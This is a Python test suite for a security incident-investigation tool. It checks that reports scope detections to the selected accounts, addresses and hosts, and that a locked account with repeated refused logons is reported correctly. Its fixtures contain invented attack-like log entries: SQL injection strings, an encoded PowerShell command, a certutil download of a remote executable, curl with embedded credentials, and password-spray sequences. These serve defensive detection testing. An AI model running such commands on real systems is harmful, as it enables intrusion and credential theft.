"""The report is about the values the user selected (relevance.py), and an account that something keeps trying though
it is refused is told as that (lockout.py). Owner, 2026-12-22: an investigation of one locked account came back with
thousands of unrelated detections. Invented events only."""
import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from relevance_case import (  # noqa: E402
    T0, _ids_alert, _ingest_raw, _read_findings_sheet, _run_pipeline, _win_4624, _win_4625, _win_4688, _win_4740,
    _win_4767, _win_4771)

APP, WEB, DC = "app-01.corp.example", "web-01.corp.example", "dc-01.corp.example"
PW = "Ex4mple!Pass99"


def web(t, text, host=WEB):
    return {"_time": str(t), "index": "web", "sourcetype": "access", "host": host, "_raw": text}


class Case(unittest.TestCase):
    def report(self, seeds, rows, found=(), others=None):
        """(res, model, episodes, report text) of a case with these seeds and events: `rows` is what the first seed's
        search returned, `others` {seed number: what its own did}."""
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.ed = ed = Path(tmp.name) / "case" / "entities"
        ed.mkdir(parents=True)
        (ed.parent / "investigation.json").write_text(json.dumps({"slug": "case", "name": "Case"}), encoding="utf-8")
        case = {"seeds": [{"slug": f"0{i}_x", **({"value": s} if isinstance(s, str) else s)}
                          for i, s in enumerate(seeds)]}
        (ed / "case.json").write_text(json.dumps(case), encoding="utf-8")
        if found:
            (ed / "credentials_found.json").write_text(json.dumps(list(found)), encoding="utf-8")
        by = {}
        for i, theirs in {0: rows, **(others or {})}.items():
            for r in theirs:
                by.setdefault((i, r["index"], r["sourcetype"]), []).append(r)
        for (i, idx, st), rs in by.items():
            _ingest_raw(ed, f"seeds/0{i}_x/raw/{idx}__{st.replace(':', '_')}", idx, st, rs, case)
        self.res, self.model, self.wins, ep, self.snap, md = _run_pipeline(ed, title="Case")
        return self.res, self.model, ep, md

    def titles(self, ep):
        return sorted({s["f"]["title"] for e in ep["all"] for s in ([e["obj"]] if e["kind"] == "detection" else []) + e["inside"]})


class RelevanceTest(Case):
    NOISE = [_ids_alert(T0 + 60 * i, WEB, f"198.51.100.{i + 1}", "203.0.113.5", f"Probe {i}") for i in range(12)] + [
        web(T0 + 900, f'198.51.100.77 - bob "GET /a?id=1\' UNION SELECT 1,2-- HTTP/1.1" 200 5 host={WEB}'),
        _win_4688(T0 + 950, APP, "bob", "0x21", "0x11", "0x99", f"cmd.exe /c curl -u bob:{PW} https://api.example.com/x")]

    def test_other_peoples_activity_is_counted_and_kept_in_the_workbook(self):
        own = _win_4688(T0 + 100, APP, "alice", "0x20", "0x10", "0x98", "powershell.exe -enc SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAKQA=")
        res, model, ep, md = self.report(["alice"], [own, *self.NOISE])
        self.assertEqual({h for e in ep["all"] for s in [e["obj"]] + e["inside"] for h in s["hosts"]}, {APP})
        self.assertEqual(model["creds"], [])
        story = md.split("## Scope")[0]
        for theirs in ("bob", PW, "198.51.100.77", "Probe 3", "UNION"):
            self.assertNotIn(theirs, story)
        left = sum(res["left_out"].values())
        self.assertIn(f"{left:,} other detections in the same logs do not name alice", md)
        self.assertEqual(left + sum(f["relevance"] != "unrelated" for f in res["all_findings"]), len(res["all_findings"]))
        from voyager.analyzers import incident as inc
        inc.write_workbook(self.ed / "w.xlsx", res, self.wins, self.ed, snap=self.snap)
        cols, rows = _read_findings_sheet(self.ed / "w.xlsx")
        self.assertEqual(len(rows), len(res["all_findings"]))
        self.assertEqual(sum(r[cols.index("Relevance")] == "unrelated" for r in rows), left)

    def test_what_the_report_leaves_out_is_still_masked_in_the_digest(self):
        from voyager.sources import digest_inputs
        res, model, _, _ = self.report(["alice"], [
            _win_4624(T0, APP, "alice", "192.0.2.10", "ws-01"), _win_4624(T0 + 5, DC, "carol", "192.0.2.44", "ws-77"),
            *self.NOISE])
        parts = digest_inputs.incident_parts(self.ed, res, model, self.snap, T0)
        self.assertIn("carol", parts["accounts"])
        self.assertLessEqual({WEB, "ws-77", DC}, set(parts["hosts"]))

    def test_the_kinds_left_out_are_counted_in_fixed_words(self):
        """A module's title may name an object of the directory: neither the paragraph nor the digest may carry it."""
        from voyager.analyzers.incident import relevance
        title = "Simple LDAP bind for CN=Zelda Quimby,DC=corp,DC=example from 198.51.100.7"
        res = {"hits": [], "findings": [{"rule": "directory.simple_bind", "module": "directory", "title": title, "hits": [],
                                         "accounts": [], "addresses": ["198.51.100.7"], "hosts": [], "cat": "directory"}]}
        relevance.apply(self.ed_of({"seeds": [{"value": "alice"}]}), res, relevance.Selected(["alice"]))
        self.assertEqual(res["left_out"], {"directory: simple bind": 1})
        self.assertNotIn("Zelda", relevance.left_out_line(res))

    def ed_of(self, case):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        ed = Path(tmp.name) / "case" / "entities"
        ed.mkdir(parents=True)
        (ed / "case.json").write_text(json.dumps(case), encoding="utf-8")
        return ed

    def test_a_searched_password_only_others_events_hold_is_not_dropped(self):
        """It is not told, but it is still in the logs: nothing may take its results away for that."""
        from voyager import cred_seeds
        from voyager.analyzers import incident as inc
        gone = "Old" + PW
        self.report(["alice", {"value": PW, "slug": "01_cred-1", "kind": "credential"},
                     {"value": gone, "slug": "02_cred-2", "kind": "credential"}],
                    [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv"), *self.NOISE])
        inc.ANALYZER.analyze((), self.ed, {"entities_dir": self.ed})
        self.assertEqual([s["value"] for s, _ in cred_seeds.auto_added(self.ed, prune_stale=True)], [gone])
        self.assertEqual(cred_seeds.pending(self.ed), [])

    def test_an_account_of_another_domain_is_another_account(self):
        def run(t, dom):
            r = _win_4688(t, APP, "alice", hex(t % 9999), "0x10", "0x98", f"cmd.exe /c certutil -urlcache -f http://198.51.100.9/{dom}.exe")
            r["_raw"] = r["_raw"].replace(">CORP<", f">{dom}<")
            return r
        _, _, ep, md = self.report(["CORP\\alice"], [run(T0, "CORP"), run(T0 + 60, "OTHER")])
        self.assertEqual(sum(s["f"]["count"] for e in ep["all"] for s in [e["obj"]] + e["inside"]
                             if s["f"]["rule"] == "web.cmd"), 1)
        self.assertNotIn("OTHER.exe", md.split("## Scope")[0])

    def test_a_value_is_read_however_its_event_writes_it(self):
        from voyager.analyzers.incident.relevance import Selected
        lock = _win_4740(T0, DC, "jdoe", "ws-01")["_raw"].replace(">CORP<", ">WS-01<")
        logon = _win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01")["_raw"]
        for value, text, yes in (
                ("C:\\Tools\\sync.exe", "ran C:\\Tools\\sync.exe -q", True),
                ("C:\\Tools\\sync.exe", json.dumps({"image": "C:\\Tools\\sync.exe"}), True),
                ("C:\\Tools\\sync.exe", "ran C:\\Tools\\sync.exe2", False),
                ("00:1a:2b:3c:4d:5e", "mac=00:1A:2B:3C:4D:5E", True), ("app-01:8443", "to app-01:8443/x", True),
                ("app-01:8443", "to app-01:84431", False),
                ("jdoe@example.com", logon + " upn=jdoe@example.com", True), ("jdoe@example.com", logon, False),
                ("CORP\\jdoe", lock, True), ("2001:db8::1", "src=2001:0db8:0:0:0:0:0:1", True)):
            self.assertEqual(Selected([value]).names(text), {value} if yes else set(), (value, text))

    def test_an_address_is_one_however_a_log_writes_it(self):
        from voyager.analyzers.incident.relevance import Selected
        sel = Selected(["192.0.2.50", "2001:db8::5"])
        for text in ("::ffff:192.0.2.50", "::ffff:c000:232", "192.0.2.50:443", "[::ffff:192.0.2.50]:443"):
            self.assertEqual(sel.typed((), (text,)), {"192.0.2.50"}, text)
        self.assertEqual(sel.typed((), ("[2001:db8::5]:443",)), {"2001:db8::5"})
        for text in ("192.0.2.5", "192.0.2.5:0443", "::ffff:192.0.2.5", "192.0.2.50:", "192.0.2.50:x"):
            self.assertEqual(sel.typed((), (text,)), set(), text)
        self.assertEqual(sel.names("connection from ::ffff:192.0.2.50 port 5000"), {"192.0.2.50"})
        self.assertEqual(Selected(["192.0.2.50"]).names("from ::ffff:192.0.2.50 port 5000"), {"192.0.2.50"})
        self.assertEqual(Selected(["::ffff:192.0.2.50"]).names("from 192.0.2.50 port 5000"), {"::ffff:192.0.2.50"})

    def test_a_longer_name_is_another_name(self):
        _, _, ep, _ = self.report(["alice"], [
            _win_4688(T0, APP, "alice2", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv"),
            web(T0 + 9, "192.0.2.1 - malice \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5")])
        self.assertEqual(ep["all"], [])

    def test_a_password_disclosed_for_the_account_keeps_its_uses_and_nobody_elses(self):
        rows = [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", f"cmd.exe /c curl -u alice:{PW} https://api.example.com/x"),
                web(T0 + 600, f"POST /login user=carol&password={PW}&x=1' UNION SELECT 1,2--"),
                web(T0 + 700, f"POST /login user=dave&password=Zz{PW}77&x=1' UNION SELECT 3,4--")]
        res, model, ep, _ = self.report(["alice", {"value": PW, "slug": "01_cred-1", "kind": "credential"}], rows)
        kept = {res["hits"][i]["t"] for i in res["own_hits"]}
        self.assertEqual(kept, {T0, T0 + 600})
        self.assertIn(PW, {r["value"] for r in model["creds"]})

    def test_a_shared_host_address_or_second_brings_nothing_in(self):
        rows = [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv & ping 198.51.100.9"),
                web(T0, "198.51.100.9 - bob \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5", host=APP)]
        res, _, ep, _ = self.report(["alice"], rows)
        self.assertNotIn("web.sqli", {f["rule"] for f in res["findings"]})
        self.assertIn("web.sqli", {f["rule"] for f in res["all_findings"]})

    def test_the_same_thing_again_is_one_episode_and_another_client_is_another(self):
        def sqli(t, ip):
            return web(t, f"{ip} - alice \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5")
        day = 86400
        _, _, ep, _ = self.report(["alice"], [sqli(T0 + i * day // 2, "192.0.2.1") for i in range(5)])
        got = [s["f"] for e in ep["all"] for s in [e["obj"]] + e["inside"] if s["f"]["rule"] == "web.sqli"]
        self.assertEqual([(f["count"], f["t1"] - f["t0"]) for f in got], [(5, 2 * day)])

    def test_two_selected_values_each_keep_their_own(self):
        rows = [_win_4688(T0, APP, "alice", "0x20", "0x10", "0x98", "cmd.exe /c whoami /priv"),
                web(T0 + 60, "203.0.113.66 - - \"GET /a?id=1' UNION SELECT 1,2-- HTTP/1.1\" 200 5"), *self.NOISE]
        _, _, ep, _ = self.report(["alice", "203.0.113.66"], rows)
        self.assertEqual({k for e in ep["all"] for k in e["keyed_by"]}, {"alice", "203.0.113.66"})
        self.assertNotIn("IDS alert", self.titles(ep))

    def test_a_case_with_no_selected_value_keeps_everything(self):
        res, _, ep, _ = self.report([{"value": PW, "slug": "00_cred-1", "kind": "credential"}], self.NOISE)
        self.assertEqual(res["left_out"], {})
        self.assertIn("IDS alert", self.titles(ep))

    def test_a_selected_host_keeps_what_happened_on_it(self):
        _, _, ep, _ = self.report(["app-01"], self.NOISE)
        self.assertEqual({h for e in ep["all"] for s in [e["obj"]] + e["inside"] for h in s["hosts"]}, {APP})


class RefusedAccountTest(Case):
    def refused(self, n=30, step=15, start=T0 + 660, ip="192.0.2.10", ws="ws-01", acct="jdoe", code="0xc0000234"):
        return [_win_4625(start + i * step, APP, acct, ip, ws, code) for i in range(n)]

    def lead(self, rows, seeds=("jdoe",)):
        *_, md = self.report(list(seeds), rows)
        return (self.snap["behaviour"]["lead"] or {}).get("kind"), md

    def test_a_refused_account_something_keeps_trying_opens_the_report(self):
        kind, md = self.lead([_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), _win_4740(T0 + 600, DC, "jdoe", "ws-01"),
                              *self.refused(), *RelevanceTest.NOISE])
        self.assertEqual(kind, "refused_account")
        opening = md.split("## What happened")[1][:900]
        self.assertIn("The account jdoe is locked, and something keeps trying it: 30 refused logons", opening)
        self.assertIn(" by tries from ws-01.", opening)
        self.assertIn("192.0.2.10 (ws-01) on app-01.corp.example (30, about every 15 s)", opening)
        self.assertNotIn("Password guessing", md)

    def test_a_lockout_record_names_the_computer_that_locked_the_account(self):
        """A real one: no caller field, and the calling computer where another event has the domain."""
        real = _win_4740(T0 + 600, DC, "jdoe", "-")
        real["_raw"] = real["_raw"].replace(">CORP<", ">WS-01<")
        for seed in ("jdoe", "CORP\\jdoe"):
            for lock in (real, _win_4740(T0 + 600, DC, "jdoe", "WS-01")):
                kind, md = self.lead([_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), lock, *self.refused()], (seed,))
                self.assertEqual(kind, "refused_account")
                self.assertRegex(md, r"It was locked at [^.]+ by tries from WS-01\.")

    def test_the_records_of_one_account_are_one_however_they_give_its_domain(self):
        rows = [_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), _win_4740(T0 + 600, DC, "jdoe", "WS-01"),
                *self.refused(3), *(_win_4771(T0 + 1200 + 60 * i, DC, "jdoe", "192.0.2.10") for i in range(4))]
        for r in rows[-4:]:
            r["_raw"] = r["_raw"].replace("<Data Name='TargetDomainName'>CORP</Data>", "")
        kind, md = self.lead(rows)
        self.assertEqual(kind, "refused_account")
        self.assertIn("7 refused logons", md)
        self.assertIn(" by tries from WS-01.", md)

    def test_wrong_passwords_until_the_lockout_are_guessing(self):
        kind, md = self.lead(self.refused(35, code="0xc000006a", start=T0) + [_win_4740(T0 + 600, DC, "jdoe", "ws-01")]
                             + self.refused())
        self.assertNotEqual(kind, "refused_account")
        self.assertIn("Password guessing", md)

    def test_a_logon_from_a_new_client_while_refused_is_not_explained_away(self):
        ok = _win_4624(T0 + 3000, APP, "jdoe", "203.0.113.9", "ws-99")
        rows = [_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), *self.refused()]
        self.assertNotEqual(self.lead([*rows, ok])[0], "refused_account")
        self.assertEqual(self.lead([*rows, _win_4767(T0 + 2900, DC, "jdoe"), ok])[0], "benign")

    def test_a_client_that_fails_against_many_accounts_is_not_one_saved_password(self):
        others = [r for a in ("a1", "a2", "a3") for r in self.refused(2, acct=a)]
        self.assertNotEqual(self.lead([*self.refused(), *others])[0], "refused_account")
        # another client's failures say nothing about this one
        elsewhere = [r for a in ("a1", "a2", "a3") for r in self.refused(2, acct=a, ip="192.0.2.99", ws="ws-9")]
        self.assertEqual(self.lead([*self.refused(), *elsewhere])[0], "refused_account")

    def spray(self, accounts=40, tries=6, ip="203.0.113.9"):
        """One client's wrong passwords against jdoe and as many other accounts, within five minutes."""
        names = ["jdoe", *(f"u{i:02d}" for i in range(accounts))]
        return [_win_4625(T0 + 7200 + (k * len(names) + i) * 300 // (tries * len(names)), APP, a, ip, "ws-66", "0xc000006a")
                for k in range(tries) for i, a in enumerate(names)]

    def test_a_spray_that_reaches_the_account_is_told_and_not_explained_away(self):
        known = _win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01")
        kind, md = self.lead([known, *self.spray(), _win_4740(T0 + 7600, DC, "jdoe", "ws-66"),
                              *self.refused(start=T0 + 7700)])
        self.assertNotEqual(kind, "refused_account")
        self.assertIn("Password guessing", md)
        _, md = self.lead([known, *self.spray(tries=1)])
        self.assertIn("Password guessing", md)

    def test_a_spray_that_never_reaches_the_account_is_counted_as_left_out(self):
        rows = [r for r in self.spray() if ">jdoe<" not in r["_raw"]]
        self.lead([_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"), *rows])
        self.assertEqual(self.res["left_out"], {"Password guessing": 1})
        self.assertEqual([(f["rule"], f["relevance"]) for f in self.res["all_findings"]], [("auth.guessing", "unrelated")])

    def test_the_tries_that_locked_the_account_do_not_make_its_refusals_guessing(self):
        """What an outdated saved password looks like: a few wrong tries, the lockout, and refusals from then on."""
        kind, md = self.lead([_win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01"),
                              *self.refused(5, code="0xc000006a", start=T0 + 500), _win_4740(T0 + 600, DC, "jdoe", "ws-01"),
                              *self.refused()])
        self.assertEqual(kind, "refused_account")
        self.assertNotIn("Password guessing", md)

    def test_a_first_logon_after_wrong_passwords_is_not_explained_away(self):
        known = _win_4624(T0, APP, "jdoe", "192.0.2.10", "ws-01")
        wrong = self.refused(4, code="0xc000006a", start=T0 + 7200, ip="203.0.113.9", ws="ws-66")
        for ip in ("203.0.113.9", "203.0.113.8"):       # the client that failed, or another new one
            kind, _ = self.lead([known, *wrong, _win_4624(T0 + 7300, APP, "jdoe", ip, "ws-66"),
                                 *self.refused(start=T0 + 7660)])
            self.assertNotEqual(kind, "refused_account", ip)
        kind, _ = self.lead([known, *wrong[:1], _win_4624(T0 + 7300, APP, "jdoe", "192.0.2.10", "ws-01"),
                             *self.refused(start=T0 + 7660)])
        self.assertEqual(kind, "refused_account")       # its own usual client, after a typing error elsewhere

    def test_two_accounts_are_judged_apart(self):
        rows = self.refused() + self.refused(35, code="0xc000006a", start=T0, acct="kate", ip="192.0.2.30", ws="ws-3") \
            + self.refused(acct="kate", ip="192.0.2.30", ws="ws-3")
        kind, md = self.lead(rows, ("jdoe", "kate"))
        self.assertNotEqual(kind, "refused_account")        # kate's guessing is not under a headline about jdoe
        self.assertIn("The account jdoe is locked", md)
        self.assertNotIn("The account kate is locked", md)


if __name__ == "__main__":
    unittest.main()
